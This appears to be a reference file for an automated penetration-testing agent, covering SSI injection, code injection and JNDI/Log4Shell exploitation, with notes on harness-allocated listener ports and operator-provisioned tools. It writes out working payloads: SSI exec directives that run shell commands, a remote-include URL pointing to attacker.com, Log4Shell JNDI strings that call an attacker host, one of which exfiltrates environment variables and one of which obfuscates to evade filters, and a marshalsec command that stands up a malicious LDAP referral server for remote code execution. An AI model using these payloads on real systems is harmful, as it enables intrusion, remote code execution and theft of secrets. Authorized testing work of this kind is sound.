# Code & Include Injection — SSI, code injection, JNDI/Log4Shell

> Server-Side Template Injection (SSTI, WSTG-INPV-18) is its own skill —
> **`web-injection-ssti`** (per-engine RCE, blind oracles, the option-injection sub-class).

## SSI Injection (WSTG-INPV-08)

Inject SSI directives into any reflected input. Confirm SSI is enabled (`.shtml` is a hint, not required; check server config/fingerprint). Probe with SSI-relevant chars `<!#=/."->` `[a-zA-Z0-9]`:
```html
<!--#echo var="VAR" -->                        <!-- print a var -->
<!--#include virtual="FILENAME" -->             <!-- include file/CGI output -->
<!--#exec cmd="OS_COMMAND" -->                  <!-- run a shell command (RCE) -->
```
`exec` is disabled by default on most modern web servers but is the most severe of the three. SSI directives also land via headers reflected into a dynamically built page:
```http
Referer: <!--#exec cmd="/bin/ps ax"-->
User-Agent: <!--#include virtual="/proc/version"-->
```


## Code Injection (WSTG-INPV-11)

Get user input executed as code by the application's scripting engine (PHP/ASP/etc.) — distinct from OS command injection.

```
https://www.example.com/uptime.php?pin=https://attacker.com/cs.jpg?&cmd=uname%20-a
```
Gray-box: hunt for user-controlled data round-tripping through a file (or `eval`-equivalent) before execution:
```asp
Set f = fso.OpenTextFile(Server.MapPath("data.txt"), 8, True)
f.Write Request("Data") & vbCrLf
...
Server.Execute("data.txt")
```


## JNDI Injection / Log4Shell (CVE-2021-44228)

Attacker-controlled input reaches a JNDI lookup, resolved over LDAP/RMI/DNS to an attacker-hosted resource, loading and executing a remote Java class (or leaking data via DNS). Log4j `<=2.14.1` evaluates `${jndi:...}` inside any logged string (Log4Shell); the class covers any `InitialContext.lookup()` fed user input (Spring, Struts, custom code).

**Where the payload lands** — anything logged or passed to a lookup: User-Agent, X-Forwarded-For and other headers, form fields, usernames, HTTP paths, chat messages, downstream-logged data (second-order).

`<LISTENER_PORT>` below is a port the harness allocated to you (your assignment's, or one booked with `listener_request(purpose)`: `shell` / `http` / `c2`) — never a tool default.

```
${jndi:ldap://<ATTACKER>:<LISTENER_PORT>/x} # classic
${jndi:dns://<ATTACKER>/x}                  # DNS callback = blind confirmation
${jndi:ldap://${env:USER}.<ATTACKER>/x}     # exfiltrate env vars via the hostname
${${lower:j}ndi:${lower:l}dap://...}        # nested-lookup WAF/obfuscation bypass
```

**Confirm blind** with an out-of-band listener (interactsh, Burp Collaborator, DNS canary).

**Operator-provisioned:** `interactsh-client` for the interactsh workflow. Check
`command -v interactsh-client`; if missing, hand back the exact prerequisite (the
executable on the pod's PATH and an approved callback service). Workers never install
it or build a replacement (`rules/core.md` §5).

**Escalate to RCE** — malicious LDAP/RMI referral server:
```bash
# marshalsec and the kits below are not in the image: operator-provisioned (absent: hand back)
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://<ATTACKER>:<HTTP_LISTENER_PORT>/#Exploit" <LISTENER_PORT>
# LDAP referral on <LISTENER_PORT>; the class is served from a second port booked with listener_request("http")
# or the all-in-one JNDI-Exploit-Kit / rogue-jndi
```
Post-JDK-8u191/11.0.1 remote-codebase class loading is disabled by default; use local-gadget chains (Tomcat `BeanFactory`, Groovy) served by those kits. The vulnerable component is usually a Java app server/framework — pair with `internal-methodology` (`skill_ref('internal-methodology', 'middleware')`) for the app-server foothold.

Callback fires but no class loads, or the JDK is newer than those versions: `jndi-modern.md` (restriction table, `MemoryUserDatabaseFactory`, Log4j 1.x, tool command shapes).
